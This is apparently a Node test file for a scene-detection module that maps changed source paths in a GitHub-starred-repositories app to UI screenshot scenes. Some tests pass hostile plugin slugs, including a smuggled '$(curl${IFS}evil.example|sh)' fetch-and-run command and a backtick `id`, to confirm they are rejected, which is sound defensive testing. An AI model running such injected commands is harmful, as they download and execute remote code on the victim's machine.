/* Tests for the UI change detection and scene mapping in detect.mjs.
 * Run: node test-detect.mjs */
import { readFileSync } from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  isIgnoredPath,
  isI18nWiringPath,
  isDesktopBridgeOnlyDiff,
  classifyPath,
  classifyLocaleKeys,
  classifyLocaleFile,
  mapPathsToScenes,
  collectChangedPaths,
  diffTopLevelKeys,
  diffLocaleKeys,
  ALL_SCENES,
  VIEW_SCENES,
  SETTINGS_TABS,
  VIEW_TO_SCENES,
  SCENE_VARIANTS,
  MODAL_COMPONENT_VARIANTS,
} from './detect.mjs';

const TEST_DIR = path.dirname(fileURLToPath(import.meta.url));
const WEB_HASH_ROUTE_PATH = path.resolve(TEST_DIR, '../../src/utils/webHashRoute.ts');

/**
 * Parse CONSOLIDATED_SETTINGS_SECTIONS and LEGACY_TAB_TARGETS from
 * src/utils/webHashRoute.ts so CI fails if SETTINGS_TABS diverges from
 * production routing.
 */
function parseWebHashRouteSettingsContract(source) {
  const sectionsMatch = source.match(
    /export const CONSOLIDATED_SETTINGS_SECTIONS\s*=\s*\[([\s\S]*?)\]\s*as const;/,
  );
  if (!sectionsMatch) {
    throw new Error('Could not find CONSOLIDATED_SETTINGS_SECTIONS in src/utils/webHashRoute.ts');
  }
  const sections = [...sectionsMatch[1].matchAll(/'([^']+)'/g)].map((m) => m[1]);

  const targetsMatch = source.match(/const LEGACY_TAB_TARGETS\s*:[^=]+=\s*\{([\s\S]*?)\n\};/);
  if (!targetsMatch) {
    throw new Error('Could not find LEGACY_TAB_TARGETS in src/utils/webHashRoute.ts');
  }
  const targets = {};
  for (const line of targetsMatch[1].split('\n')) {
    const entry = line.match(
      /^\s*([A-Za-z0-9_]+)\s*:\s*\{\s*section:\s*'([^']+)'(?:,\s*subTab:\s*'([^']+)')?\s*\}/,
    );
    if (entry) {
      targets[entry[1]] = entry[3]
        ? { section: entry[2], subTab: entry[3] }
        : { section: entry[2] };
    }
  }
  return { sections, targets };
}

let failures = 0;
const check = (name, actual, expected) => {
  const actualStr = JSON.stringify(actual);
  const expectedStr = JSON.stringify(expected);
  if (actualStr !== expectedStr) {
    failures += 1;
    console.error(`FAIL ${name}:\n  expected: ${expectedStr}\n  got:      ${actualStr}`);
  } else {
    console.log(`ok   ${name}`);
  }
};

// 0. Scene catalog invariants
check(
  'all settings tabs have unique scene names',
  new Set(SETTINGS_TABS.map((t) => t.scene)).size,
  SETTINGS_TABS.length,
);
check('ALL_SCENES is views plus settings tabs', ALL_SCENES, [
  ...VIEW_SCENES,
  ...SETTINGS_TABS.map((t) => t.scene),
]);
check(
  'settings view expands to every settings scene',
  VIEW_TO_SCENES.settings,
  SETTINGS_TABS.map((t) => t.scene),
);
check(
  'every interaction variant has a unique spec',
  new Set(SCENE_VARIANTS.map((v) => v.spec)).size,
  SCENE_VARIANTS.length,
);
check(
  'every interaction variant builds on a known base scene',
  SCENE_VARIANTS.every((v) => ALL_SCENES.includes(v.baseScene) || v.baseScene === 'login'),
  true,
);
check(
  'every modal component variant spec exists in SCENE_VARIANTS',
  Object.values(MODAL_COMPONENT_VARIANTS)
    .flatMap((s) => s.split(/\s+/))
    .every((spec) => SCENE_VARIANTS.some((v) => v.spec === spec)),
  true,
);

// 0b. Consolidated settings tab route parity contract (against src/utils/webHashRoute.ts)
{
  const webHashRouteSrc = readFileSync(WEB_HASH_ROUTE_PATH, 'utf8');
  const { sections, targets } = parseWebHashRouteSettingsContract(webHashRouteSrc);
  const sectionSet = new Set(sections);
  check('parsed CONSOLIDATED_SETTINGS_SECTIONS is non-empty', sections.length > 0, true);
  check('parsed LEGACY_TAB_TARGETS is non-empty', Object.keys(targets).length > 0, true);
  for (const tab of SETTINGS_TABS) {
    const target = targets[tab.tab];
    check(`SETTINGS_TABS[${tab.tab}] exists in LEGACY_TAB_TARGETS`, Boolean(target), true);
    check(
      `SETTINGS_TABS[${tab.tab}].section is in CONSOLIDATED_SETTINGS_SECTIONS`,
      sectionSet.has(tab.section),
      true,
    );
    check(
      `SETTINGS_TABS[${tab.tab}].section matches LEGACY_TAB_TARGETS`,
      tab.section,
      target?.section,
    );
    check(
      `SETTINGS_TABS[${tab.tab}].subTab matches LEGACY_TAB_TARGETS`,
      tab.subTab ?? null,
      target?.subTab ?? null,
    );
  }
  const coveredSections = new Set(SETTINGS_TABS.map((t) => t.section));
  check(
    'every CONSOLIDATED_SETTINGS_SECTIONS entry is covered by SETTINGS_TABS',
    sections.every((s) => coveredSections.has(s)),
    true,
  );
}

// 1. isIgnoredPath tests
check('test file in src is ignored', isIgnoredPath('src/App.contextSidebar.test.tsx'), true);
check('test file with spec is ignored', isIgnoredPath('src/components/foo.spec.ts'), true);
check(
  '__tests__ file is ignored',
  isIgnoredPath('src/features/repositories/__tests__/repo.test.ts'),
  true,
);
check('src/test fixture is ignored', isIgnoredPath('src/test/setup.ts'), true);
check('markdown file is ignored', isIgnoredPath('README.md'), true);
check('nested markdown is ignored', isIgnoredPath('docs/plugins/v1-development.md'), true);
check(
  'plugin readme is ignored',
  isIgnoredPath('examples/plugins/repo-custom-fields/README.md'),
  true,
);
check(
  'plugin worker is ignored',
  isIgnoredPath('examples/plugins/markdown-exporter/worker.js'),
  true,
);
check(
  'plugin ui readme is ignored',
  isIgnoredPath('examples/plugins/repo-custom-fields/ui/README.md'),
  true,
);
check('version-info.xml is ignored', isIgnoredPath('version-info.xml'), true);
check('LICENSE is ignored', isIgnoredPath('LICENSE'), true);
check('workflow is ignored', isIgnoredPath('.github/workflows/ci.yml'), true);
check('vscode is ignored', isIgnoredPath('.vscode/settings.json'), true);
check('tsconfig is ignored', isIgnoredPath('tsconfig.json'), true);
check('electron backend is ignored', isIgnoredPath('electron/main.js'), true);
check('electron preload is ignored', isIgnoredPath('electron/preload.js'), true);
check('LandingPage is ignored', isIgnoredPath('LandingPage/index.html'), true);
check('backend service is ignored', isIgnoredPath('src/services/logger.ts'), true);
check('store persistence is ignored', isIgnoredPath('src/store/persistence/shardStorage.ts'), true);
check(
  'store normalizers is ignored',
  isIgnoredPath('src/store/normalizers/persistedState.ts'),
  true,
);
check('types are ignored', isIgnoredPath('src/types/index.ts'), true);
check('store types are ignored', isIgnoredPath('src/store/types.ts'), false);
check('non-UI utils are ignored', isIgnoredPath('src/utils/lanAddress.ts'), true);
check('crypto utils are ignored', isIgnoredPath('src/utils/cryptoRandom.ts'), true);
check('clipboard utils are ignored', isIgnoredPath('src/utils/clipboardUtils.ts'), true);
check('polyfills is ignored', isIgnoredPath('src/polyfills.ts'), true);
check('package.json is ignored', isIgnoredPath('package.json'), true);
check('package-lock.json is ignored', isIgnoredPath('package-lock.json'), true);

check('UI component is not ignored', isIgnoredPath('src/components/GistView.tsx'), false);
check('UI helper repoSearch is not ignored', isIgnoredPath('src/utils/repoSearch.ts'), false);
check(
  'plugin UI index.js is not ignored',
  isIgnoredPath('examples/plugins/repo-custom-fields/ui/index.js'),
  false,
);
check(
  'plugin UI style.css is not ignored',
  isIgnoredPath('examples/plugins/repo-custom-fields/ui/style.css'),
  false,
);
check(
  'plugin UI index.html is not ignored',
  isIgnoredPath('examples/plugins/repo-custom-fields/ui/index.html'),
  false,
);
check(
  'plugin manifest is not ignored',
  isIgnoredPath('examples/plugins/repo-custom-fields/manifest.json'),
  false,
);
check('index.css is not ignored', isIgnoredPath('src/index.css'), false);
check('themeTokens is not ignored', isIgnoredPath('src/types/themeTokens.ts'), false);
check('theme.css is not ignored', isIgnoredPath('src/styles/theme.css'), false);

// 2. classifyPath tests — top-level views
check('gists component', classifyPath('src/components/GistView.tsx'), 'gists');
check('gists feature', classifyPath('src/features/gists/hooks/useGist.ts'), 'gists');
check('gists slice', classifyPath('src/store/slices/gistSlice.ts'), 'gists');
check('gists helper', classifyPath('src/utils/gistUtils.ts'), 'gists');

check('releases component', classifyPath('src/components/ReleaseTimeline.tsx'), 'releases');
check('releases asset filter', classifyPath('src/components/AssetFilterManager.tsx'), 'releases');
check('releases feature', classifyPath('src/features/releases/hooks/useReleases.ts'), 'releases');
check('releases asset helper', classifyPath('src/utils/releaseAssets.ts'), 'releases');

check('forks component', classifyPath('src/components/ForkTimeline.tsx'), 'forks');
check('forks feature', classifyPath('src/features/forks/hooks/useForks.ts'), 'forks');

check('discovery component', classifyPath('src/components/DiscoveryView.tsx'), 'discovery');
check(
  'discovery subscription card',
  classifyPath('src/components/SubscriptionRepoCard.tsx'),
  'discovery',
);
check('discovery feed modal', classifyPath('src/components/TelegramMessageModal.tsx'), 'discovery');
check(
  'discovery feed settings modal',
  classifyPath('src/components/XTweetSettingsModal.tsx'),
  'discovery',
);
check(
  'discovery feature',
  classifyPath('src/features/discovery/hooks/useDiscovery.ts'),
  'discovery',
);
check('discovery helper', classifyPath('src/utils/discoveryFeeds.ts'), 'discovery');

check('repositories list', classifyPath('src/components/RepositoryList.tsx'), 'repositories');
check('repositories card', classifyPath('src/components/RepositoryCard.tsx'), 'repositories');
check(
  'repositories bulk toolbar',
  classifyPath('src/components/BulkActionToolbar.tsx'),
  'repositories',
);
check(
  'repositories chat feature',
  classifyPath('src/features/repository-chat/components/ChatSheet.tsx'),
  'repositories',
);
check('repositories search helper', classifyPath('src/utils/repoSearch.ts'), 'repositories');
check(
  'repositories card actions helper',
  classifyPath('src/utils/repositoryCardActions.ts'),
  'repositories',
);
check('repositories category helper', classifyPath('src/utils/categoryUtils.ts'), 'repositories');

// 3. classifyPath — Settings tabs map panel-by-panel
check(
  'settings shell maps to whole settings view',
  classifyPath('src/components/SettingsPanel.tsx'),
  'settings',
);
check(
  'settings feature hook is deferred (follows the panels)',
  classifyPath('src/features/settings/hooks/useSettings.ts'),
  'deferred',
);
check(
  'configuration slice maps to settings',
  classifyPath('src/store/slices/configurationSlice.ts'),
  'settings',
);
check(
  'general panel maps to general scene',
  classifyPath('src/components/settings/GeneralPanel.tsx'),
  ['settings-general'],
);
check(
  'bookmarklet wizard card maps to general scene',
  classifyPath('src/components/settings/BookmarkletWizardCard.tsx'),
  ['settings-general'],
);
check(
  'appearance panel maps to appearance scene',
  classifyPath('src/components/settings/AppearancePanel.tsx'),
  ['settings-appearance'],
);
check(
  'theme settings card maps to appearance scene',
  classifyPath('src/components/settings/ThemeSettingsCard.tsx'),
  ['settings-appearance'],
);
check(
  'repository card actions maps to appearance scene',
  classifyPath('src/components/settings/RepositoryCardActionsSettings.tsx'),
  ['settings-appearance'],
);
check(
  'star sync panel maps to star-sync scene',
  classifyPath('src/components/settings/StarSyncPanel.tsx'),
  ['settings-star-sync'],
);
check(
  'ai config panel spans its scene and the add/edit form variant',
  classifyPath('src/components/settings/AIConfigPanel.tsx'),
  ['settings-ai', 'settings-ai-config-form'],
);
check(
  'webdav panel spans its scene and the config form variant',
  classifyPath('src/components/settings/WebDAVPanel.tsx'),
  ['settings-webdav', 'settings-webdav-config-form'],
);
check(
  'backup panel maps to backup scene',
  classifyPath('src/components/settings/BackupPanel.tsx'),
  ['settings-backup'],
);
check(
  'backend panel maps to backend scene',
  classifyPath('src/components/settings/BackendPanel.tsx'),
  ['settings-backend'],
);
check(
  'category panel maps to category scene',
  classifyPath('src/components/settings/CategoryPanel.tsx'),
  ['settings-category'],
);
check(
  'menu panel maps to menu scene',
  classifyPath('src/components/settings/MenuManagementPanel.tsx'),
  ['settings-menu'],
);
check(
  'data panel maps to data scene',
  classifyPath('src/components/settings/DataManagementPanel.tsx'),
  ['settings-data'],
);
check(
  'logs panel maps to logs scene',
  classifyPath('src/components/settings/DiagnosticLogsPanel.tsx'),
  ['settings-logs'],
);
check(
  'network panel maps to network scene',
  classifyPath('src/components/settings/NetworkPanel.tsx'),
  ['settings-network'],
);
check('mcp panel maps to mcp scene', classifyPath('src/components/settings/McpSettingsPanel.tsx'), [
  'settings-mcp',
]);
check(
  'vector search spans its scene and the deploy-guide variant',
  classifyPath('src/components/settings/VectorSearchSettings.tsx'),
  ['settings-vector-search', 'settings-vector-search-deploy-guide'],
);
check(
  'plugin settings panel maps to plugins scene',
  classifyPath('src/components/settings/PluginSettingsPanel.tsx'),
  ['settings-plugins'],
);
check(
  'plugin icon picker maps only to its dialog variant',
  classifyPath('src/components/settings/PluginIconPickerDialog.tsx'),
  ['settings-plugins-icon-picker'],
);
check(
  'plugin marketplace maps only to its dialog variants',
  classifyPath('src/components/settings/PluginMarketplaceDialog.tsx'),
  ['settings-plugins-marketplace', 'settings-plugins-sources'],
);
check(
  'push categories modal maps only to its dialog variant',
  classifyPath('src/components/settings/PushCategoriesModal.tsx'),
  ['settings-star-sync-push-modal'],
);
check(
  'data-management sub-panel maps strictly to settings-data',
  classifyPath('src/components/settings/data-management/CacheCleanupSubPanel.tsx'),
  'settings-data',
);
check(
  'include keys toggle spans backup and data scenes',
  classifyPath('src/components/settings/IncludeKeysToggle.tsx'),
  ['settings-backup', 'settings-data'],
);
check(
  'unknown settings component falls back to whole settings view',
  classifyPath('src/components/settings/SomeFuturePanel.tsx'),
  ['settings'],
);

// 4. classifyPath — plugin host code vs. individual plugin pages
check(
  'plugin infra touches repositories and plugins settings',
  classifyPath('src/plugins/pluginIcons.ts'),
  ['repositories', 'settings-plugins'],
);
check(
  'plugin client touches repositories and plugins settings',
  classifyPath('src/plugins/pluginClient.ts'),
  ['repositories', 'settings-plugins'],
);
check(
  'plugin feature touches repositories and plugins settings',
  classifyPath('src/features/plugins/hooks/usePluginAI.ts'),
  ['repositories', 'settings-plugins'],
);
check(
  'plugin page viewer touches repositories and plugins settings',
  classifyPath('src/components/PluginPageViewer.tsx'),
  ['repositories', 'settings-plugins'],
);
check(
  'plugin page modal touches repositories and plugins settings',
  classifyPath('src/components/PluginPageModal.tsx'),
  ['repositories', 'settings-plugins'],
);

check(
  'known plugin ui maps to its own spec',
  classifyPath('examples/plugins/repo-custom-fields/ui/index.js'),
  'plugin:repo-custom-fields',
);
check(
  'known plugin manifest maps to spec plus plugins settings',
  classifyPath('examples/plugins/repo-custom-fields/manifest.json'),
  ['settings-plugins', 'plugin:repo-custom-fields'],
);
check(
  'another plugin ui maps to its own spec',
  classifyPath('examples/plugins/repo-info-card/ui/index.html'),
  'plugin:repo-info-card',
);
check(
  'third plugin ui maps to its own spec',
  classifyPath('examples/plugins/repo-insights/ui/style.css'),
  'plugin:repo-insights',
);
check(
  'newly added plugin ui maps to its own spec',
  classifyPath('examples/plugins/brand-new-plugin/ui/index.html'),
  'plugin:brand-new-plugin',
);
check(
  'newly added plugin manifest maps to spec plus plugins settings',
  classifyPath('examples/plugins/brand-new-plugin/manifest.json'),
  ['settings-plugins', 'plugin:brand-new-plugin'],
);
check(
  'plugin nested ui file maps to its own spec',
  classifyPath('examples/plugins/repo-custom-fields/ui/lib/widget.js'),
  'plugin:repo-custom-fields',
);
check(
  'plugin non-ui file is ignored by classifier',
  classifyPath('examples/plugins/repo-custom-fields/scripts/build.js'),
  null,
);
check(
  'shell-metacharacter plugin slug never becomes a spec',
  classifyPath('examples/plugins/$(curl${IFS}evil.example|sh)/ui/index.html'),
  null,
);
check(
  'backtick plugin slug never becomes a spec',
  classifyPath('examples/plugins/`id`/ui/index.html'),
  null,
);
check(
  'newline plugin slug never becomes a spec',
  classifyPath('examples/plugins/foo\nbar/ui/index.html'),
  null,
);
check(
  'traversal plugin slug never becomes a spec',
  classifyPath('examples/plugins/foo..bar/ui/index.html'),
  null,
);
check(
  'space plugin slug never becomes a spec',
  classifyPath('examples/plugins/bad slug/ui/index.html'),
  null,
);
check(
  'malicious plugin manifest maps to nothing at all',
  mapPathsToScenes([
    'examples/plugins/$(curl${IFS}evil.example|sh)/manifest.json',
    'examples/plugins/$(curl${IFS}evil.example|sh)/ui/index.html',
  ]),
  [],
);

// 5. classifyPath — locales fall back to namespace scope without a key diff
check(
  'repositories locale fallback covers appearance consumers',
  classifyPath('src/locales/zh/repositories.json'),
  ['repositories', 'settings-appearance'],
);
check('gists locale', classifyPath('src/locales/zh/gists.json'), ['gists']);
check(
  'releases locale fallback covers cross-view consumers',
  classifyPath('src/locales/en/releases.json'),
  ['releases', 'repositories', 'forks', 'discovery'],
);
check('forks locale', classifyPath('src/locales/ja/forks.json'), ['forks']);
check('discovery locale', classifyPath('src/locales/zh/discovery.json'), ['discovery']);
check('settings locale', classifyPath('src/locales/zh/settings.json'), [
  'repositories',
  'settings',
]);
check('chat locale', classifyPath('src/locales/zh/chat.json'), ['repositories']);
check('search locale', classifyPath('src/locales/zh/search.json'), ['repositories']);
check(
  'plugins locale mixes repositories and plugins settings',
  classifyPath('src/locales/zh/plugins.json'),
  ['repositories', 'settings-plugins', 'discovery'],
);
check('app locale is conservative global', classifyPath('src/locales/zh/app.json'), ['global']);
check('common locale is global', classifyPath('src/locales/zh/common.json'), ['global']);
check(
  'login locale spans the login scene and its interaction variants',
  classifyPath('src/locales/zh/login.json'),
  ['login', 'login-token-finegrained', 'settings-general-token-guide'],
);

// 6. classifyPath — state containers are deferred, global chrome is global
check(
  'preference slice is deferred',
  classifyPath('src/store/slices/preferenceSlice.ts'),
  'deferred',
);
check('auth slice is deferred', classifyPath('src/store/slices/authSlice.ts'), 'deferred');
check('unknown slice is deferred', classifyPath('src/store/slices/futureSlice.ts'), 'deferred');
check('initial state is deferred', classifyPath('src/store/initialState.ts'), 'deferred');
check('schema is deferred', classifyPath('src/store/schema.ts'), 'deferred');
check(
  'timeline slice touches releases and forks',
  classifyPath('src/store/slices/timelineSlice.ts'),
  ['releases', 'forks'],
);

check('App.tsx is global', classifyPath('src/App.tsx'), 'global');
check('main.tsx is global', classifyPath('src/main.tsx'), 'global');
check('index.css spans app scenes and login', classifyPath('src/index.css'), ['global', 'login']);
check(
  'Header.tsx maps to single representative scene',
  classifyPath('src/components/Header.tsx'),
  'repositories-light',
);
check(
  'Modal.tsx is deferred (dialog shell, closed in demo)',
  classifyPath('src/components/Modal.tsx'),
  'deferred',
);
check(
  'UpdateChecker.tsx is deferred (update dialog, never open in demo)',
  classifyPath('src/components/UpdateChecker.tsx'),
  'deferred',
);
check(
  'UpdateNotificationBanner is deferred',
  classifyPath('src/components/UpdateNotificationBanner.tsx'),
  'deferred',
);
check(
  'DebugModeIndicator is deferred',
  classifyPath('src/components/DebugModeIndicator.tsx'),
  'deferred',
);
check(
  'MarkdownRenderer is deferred (collapsed notes / closed modals only)',
  classifyPath('src/components/MarkdownRenderer.tsx'),
  'deferred',
);
check(
  'BackToTop is deferred (hidden until scroll)',
  classifyPath('src/components/BackToTop.tsx'),
  'deferred',
);
check(
  'LoginScreen maps to the login scene',
  classifyPath('src/components/LoginScreen.tsx'),
  'login',
);
check(
  'token permissions helper spans login and its interaction variants',
  classifyPath('src/components/GitHubTokenPermissions.tsx'),
  ['login', 'settings-general-token-guide', 'login-token-finegrained'],
);
check(
  'plugin sources dialog maps only to its dialog variant',
  classifyPath('src/components/settings/PluginSourcesDialog.tsx'),
  ['settings-plugins-sources'],
);
check(
  'repository edit modal maps only to its dialog variant',
  classifyPath('src/components/RepositoryEditModal.tsx'),
  ['repositories-edit-modal'],
);
check(
  'release sheet maps only to its sheet variants',
  classifyPath('src/components/RepositoryReleaseSheet.tsx'),
  [
    'repositories-release-sheet',
    'repositories-release-sheet-notes',
    'repositories-release-sheet-health',
  ],
);
check(
  'repository health panel maps only to the release sheet health variant',
  classifyPath('src/components/RepositoryHealthPanel.tsx'),
  ['repositories-release-sheet-health'],
);
check(
  'repository commit sparkline maps only to the release sheet health variant',
  classifyPath('src/components/RepositoryCommitSparkline.tsx'),
  ['repositories-release-sheet-health'],
);
check(
  'watch inbox sheet maps only to its sheet variant',
  classifyPath('src/components/WatchInboxSheet.tsx'),
  ['repositories-watch-inbox'],
);
check(
  'ahead fork explorer modal maps only to its dialog variant',
  classifyPath('src/components/AheadForkExplorerModal.tsx'),
  ['repositories-ahead-fork-explorer'],
);
check(
  'star hygiene cleanup modal maps only to the star analytics variant',
  classifyPath('src/components/StarHygieneCleanupModal.tsx'),
  ['repositories-star-analytics'],
);
check(
  'repository chat sheet maps only to its sheet variant',
  classifyPath('src/components/RepositoryChatSheet.tsx'),
  ['repositories-chat-sheet'],
);
check(
  'global chat history sheet maps only to its sheet variant',
  classifyPath('src/components/GlobalChatHistorySheet.tsx'),
  ['repositories-chat-history-sheet'],
);
check(
  'readme modal maps only to its dialog variant',
  classifyPath('src/components/ReadmeModal.tsx'),
  ['repositories-readme-modal'],
);
check(
  'category edit modal maps only to its dialog variant',
  classifyPath('src/components/CategoryEditModal.tsx'),
  ['repositories-category-edit-modal'],
);
check(
  'batch star import maps only to its dialog variant',
  classifyPath('src/components/BatchStarImportDialog.tsx'),
  ['repositories-batch-star-import'],
);
check(
  'add account modal maps only to its dialog variant',
  classifyPath('src/components/AddAccountModal.tsx'),
  ['repositories-add-account-modal'],
);
check(
  'gist detail modal maps only to its dialog variant',
  classifyPath('src/components/GistDetailModal.tsx'),
  ['gists-gist-detail'],
);
check(
  'gist editor modal maps only to its dialog variant',
  classifyPath('src/components/GistEditorModal.tsx'),
  ['gists-new-gist'],
);
check(
  'filter modal maps only to its dialog variant',
  classifyPath('src/components/FilterModal.tsx'),
  ['releases-filter-modal'],
);
check(
  'release source settings modal maps only to its dialog variant',
  classifyPath('src/components/ReleaseSourceSettingsModal.tsx'),
  ['releases-source-settings'],
);
check(
  'release periodic digest drawer maps only to its drawer variant',
  classifyPath('src/components/ReleasePeriodicDigestDrawer.tsx'),
  ['releases-periodic-digest'],
);
check(
  'release monitor drawer maps only to its drawer variant',
  classifyPath('src/components/ReleaseMonitorDrawer.tsx'),
  ['releases-monitor-drawer'],
);
check(
  'fork card spans forks view and branch manage variant',
  classifyPath('src/components/ForkCard.tsx'),
  ['forks', 'forks-branch-manage'],
);
check(
  'external discovery feeds modal maps only to its dialog variant',
  classifyPath('src/components/ExternalDiscoveryFeedsModal.tsx'),
  ['discovery-external-feeds-modal'],
);
check(
  'a modal-only diff emits only its variants without base views',
  mapPathsToScenes(['src/components/RepositoryReleaseSheet.tsx']),
  [
    'repositories-release-sheet',
    'repositories-release-sheet-health',
    'repositories-release-sheet-notes',
  ],
);
check(
  'app readme modal key maps only to its dialog variant',
  classifyLocaleKeys('app', ['readmeModal']),
  ['repositories-readme-modal'],
);
check(
  'app category edit modal key maps only to its dialog variant',
  classifyLocaleKeys('app', ['categoryEditModal']),
  ['repositories-category-edit-modal'],
);
check(
  'app push categories key maps only to its dialog variant',
  classifyLocaleKeys('app', ['pushCategoriesModal']),
  ['settings-star-sync-push-modal'],
);
check(
  'app ai/webdav/vector keys carry their form variants',
  classifyLocaleKeys('app', ['aIConfigPanel', 'webDAVPanel', 'vectorSearchSettings']),
  [
    'settings-ai',
    'settings-ai-config-form',
    'settings-webdav',
    'settings-webdav-config-form',
    'settings-vector-search',
    'settings-vector-search-deploy-guide',
  ],
);
check(
  'repositories edit modal and batch star keys map only to their variants',
  classifyLocaleKeys('repositories', ['repositoryEditModal', 'batchStar']),
  ['repositories-edit-modal', 'repositories-batch-star-import'],
);
check(
  'gists modal keys map only to their editor/detail variants',
  classifyLocaleKeys('gists', ['gistEditorModal', 'gistDetailModal']),
  ['gists-new-gist', 'gists-gist-detail'],
);
check('gists list keys stay on the base scene', classifyLocaleKeys('gists', ['gistView']), [
  'gists',
]);
check(
  'releases source settings key maps only to its dialog variant',
  classifyLocaleKeys('releases', ['releaseSourceSettingsModal']),
  ['releases-source-settings'],
);
check(
  'discovery externalFeeds key maps only to its dialog variant',
  classifyLocaleKeys('discovery', ['externalFeeds']),
  ['discovery-external-feeds-modal'],
);
check(
  'auto update check hook is deferred',
  classifyPath('src/hooks/useAutoUpdateCheck.ts'),
  'deferred',
);
check(
  'settings feature hooks are deferred',
  classifyPath('src/features/settings/hooks/useUpdateActions.ts'),
  'deferred',
);
check(
  'ui button spans app scenes and login (login renders primitives)',
  classifyPath('src/components/ui/button.tsx'),
  ['global', 'login'],
);
check('src/styles/theme.css spans app scenes and login', classifyPath('src/styles/theme.css'), [
  'global',
  'login',
]);
check('vite.config.ts is global', classifyPath('vite.config.ts'), 'global');
check('themeTokens.ts spans app scenes and login', classifyPath('src/types/themeTokens.ts'), [
  'global',
  'login',
]);
check(
  'markdownUtils.ts is deferred (conditional markdown surfaces)',
  classifyPath('src/utils/markdownUtils.ts'),
  'deferred',
);
check(
  'WorkspacePageHeader maps to single representative scene',
  classifyPath('src/components/WorkspacePageHeader.tsx'),
  'repositories-light',
);
check('src/lib/utils.ts is global', classifyPath('src/lib/utils.ts'), 'global');
check(
  'public asset spans app scenes and login (login shows the logo)',
  classifyPath('public/icon.svg'),
  ['global', 'login'],
);
check(
  'unclassified component falls back to global',
  classifyPath('src/components/FutureWidget.tsx'),
  'global',
);
check(
  'unclassified feature falls back to global',
  classifyPath('src/features/future/Foo.tsx'),
  'global',
);
check('i18n infra spans app scenes and login', classifyPath('src/i18n/useT.ts'), [
  'global',
  'login',
]);
check('unmapped hook is deferred', classifyPath('src/hooks/useDialog.tsx'), 'deferred');
check('unmapped util is deferred', classifyPath('src/utils/repoUtils.ts'), 'deferred');
check('store wiring is deferred', classifyPath('src/store/useAppStore.ts'), 'deferred');
check(
  'mapped release hook keeps its precise scene',
  classifyPath('src/hooks/useReleaseArtifactActions.ts'),
  'releases',
);
check('i18n diff maps to all scenes plus login', mapPathsToScenes(['src/i18n/useT.ts']), [
  ...ALL_SCENES,
  'login',
]);
check(
  'i18n diff beside panels maps to all scenes plus login',
  mapPathsToScenes(['src/i18n/useT.ts', 'src/components/GistView.tsx']),
  [...ALL_SCENES, 'login'],
);

// 6b. Interaction variants: states a default render never shows
check(
  'token permissions diff orders its variants after the extras',
  mapPathsToScenes(['src/components/GitHubTokenPermissions.tsx']),
  ['login', 'login-token-finegrained', 'settings-general-token-guide'],
);
check(
  'global chrome diff does not trigger interaction variants',
  mapPathsToScenes(['src/App.tsx']),
  [...ALL_SCENES],
);
check(
  'token helper diff beside global chrome adds variants once',
  mapPathsToScenes(['src/App.tsx', 'src/components/GitHubTokenPermissions.tsx']),
  [...ALL_SCENES, 'login', 'login-token-finegrained', 'settings-general-token-guide'],
);
check(
  'login.json key diff keeps the variants',
  mapPathsToScenes(['src/locales/zh/login.json'], { 'src/locales/zh/login.json': ['loginScreen'] }),
  ['login', 'login-token-finegrained', 'settings-general-token-guide'],
);

// 6c. i18n wiring content diff: desktop-bridge-only changes render nothing in web
check('i18n wiring path matches module files', isI18nWiringPath('src/i18n/index.ts'), true);
check(
  'i18n wiring path matches language definitions',
  isI18nWiringPath('src/i18n/languages.ts'),
  true,
);
check('i18n wiring path skips tests', isI18nWiringPath('src/i18n/traySync.test.ts'), false);
check('i18n wiring path skips locale json', isI18nWiringPath('src/locales/zh/app.json'), false);
check('i18n wiring path skips nested paths', isI18nWiringPath('src/i18n/sub/dir/index.ts'), false);

const WIRING_BASE = [
  "import i18next from 'i18next';",
  '',
  'export async function changeAppLanguage(language) {',
  '  await i18next.changeLanguage(language);',
  '  document.documentElement.lang = language;',
  '}',
].join('\n');
const WIRING_DESKTOP = [
  "import i18next from 'i18next';",
  "import { desktopBridge } from '../services/electronProxy';",
  '',
  'export async function changeAppLanguage(language) {',
  '  await i18next.changeLanguage(language);',
  '  document.documentElement.lang = language;',
  '  if (desktopBridge.isSupported()) {',
  '    void desktopBridge.setLanguage(language);',
  '  }',
  '}',
].join('\n');
const WIRING_WEB = WIRING_BASE.replace(
  '  document.documentElement.lang = language;',
  "  document.documentElement.lang = language === 'zh' ? 'zh-CN' : language;",
);
check(
  'desktop-bridge-only wiring diff is inert',
  isDesktopBridgeOnlyDiff(WIRING_BASE, WIRING_DESKTOP),
  true,
);
check(
  'wiring diff touching web-rendered lines is not inert',
  isDesktopBridgeOnlyDiff(WIRING_BASE, WIRING_WEB),
  false,
);
check(
  'unrelated wiring diff is not inert',
  isDesktopBridgeOnlyDiff(
    WIRING_BASE,
    WIRING_BASE.replace(
      "import i18next from 'i18next';",
      "import i18next, { type i18n as I18nInstance } from 'i18next';",
    ),
  ),
  false,
);
check(
  'unreadable wiring content is not inert',
  isDesktopBridgeOnlyDiff(null, WIRING_DESKTOP),
  false,
);
check('identical wiring content is inert', isDesktopBridgeOnlyDiff(WIRING_BASE, WIRING_BASE), true);
check(
  'a pure line swap between different contents is not inert',
  isDesktopBridgeOnlyDiff(
    WIRING_BASE,
    WIRING_BASE.replace(
      '  await i18next.changeLanguage(language);\n  document.documentElement.lang = language;',
      '  document.documentElement.lang = language;\n  await i18next.changeLanguage(language);',
    ),
  ),
  false,
);
check(
  'inert i18n wiring diff maps to no scenes',
  mapPathsToScenes(['src/i18n/index.ts'], {}, new Set(['src/i18n/index.ts'])),
  [],
);
check(
  'inert i18n wiring diff beside a panel keeps the panel scene',
  mapPathsToScenes(
    ['src/i18n/index.ts', 'src/components/GistView.tsx'],
    {},
    new Set(['src/i18n/index.ts']),
  ),
  ['gists'],
);
const WIRING_SWAPPED = [
  "import i18next from 'i18next';",
  '',
  'export async function changeAppLanguage(language) {',
  '  let finalLanguage = language;',
  "  finalLanguage = 'zh';",
  '  document.documentElement.lang = finalLanguage;',
  '  finalLanguage = language;',
  '}',
].join('\n');
const WIRING_REORDER = [
  "import i18next from 'i18next';",
  '',
  'export async function changeAppLanguage(language) {',
  '  let finalLanguage = language;',
  '  finalLanguage = language;',
  "  finalLanguage = 'zh';",
  '  document.documentElement.lang = finalLanguage;',
  '}',
].join('\n');
const WIRING_WEB_FALLBACK = [
  "import i18next from 'i18next';",
  '',
  'export function resolveLanguage(desktopBridge) {',
  "  return desktopBridge ? 'zh' : 'en';",
  '}',
].join('\n');
const WIRING_WEB_FALLBACK_CHANGED = WIRING_WEB_FALLBACK.replace("'en'", "'fr'");
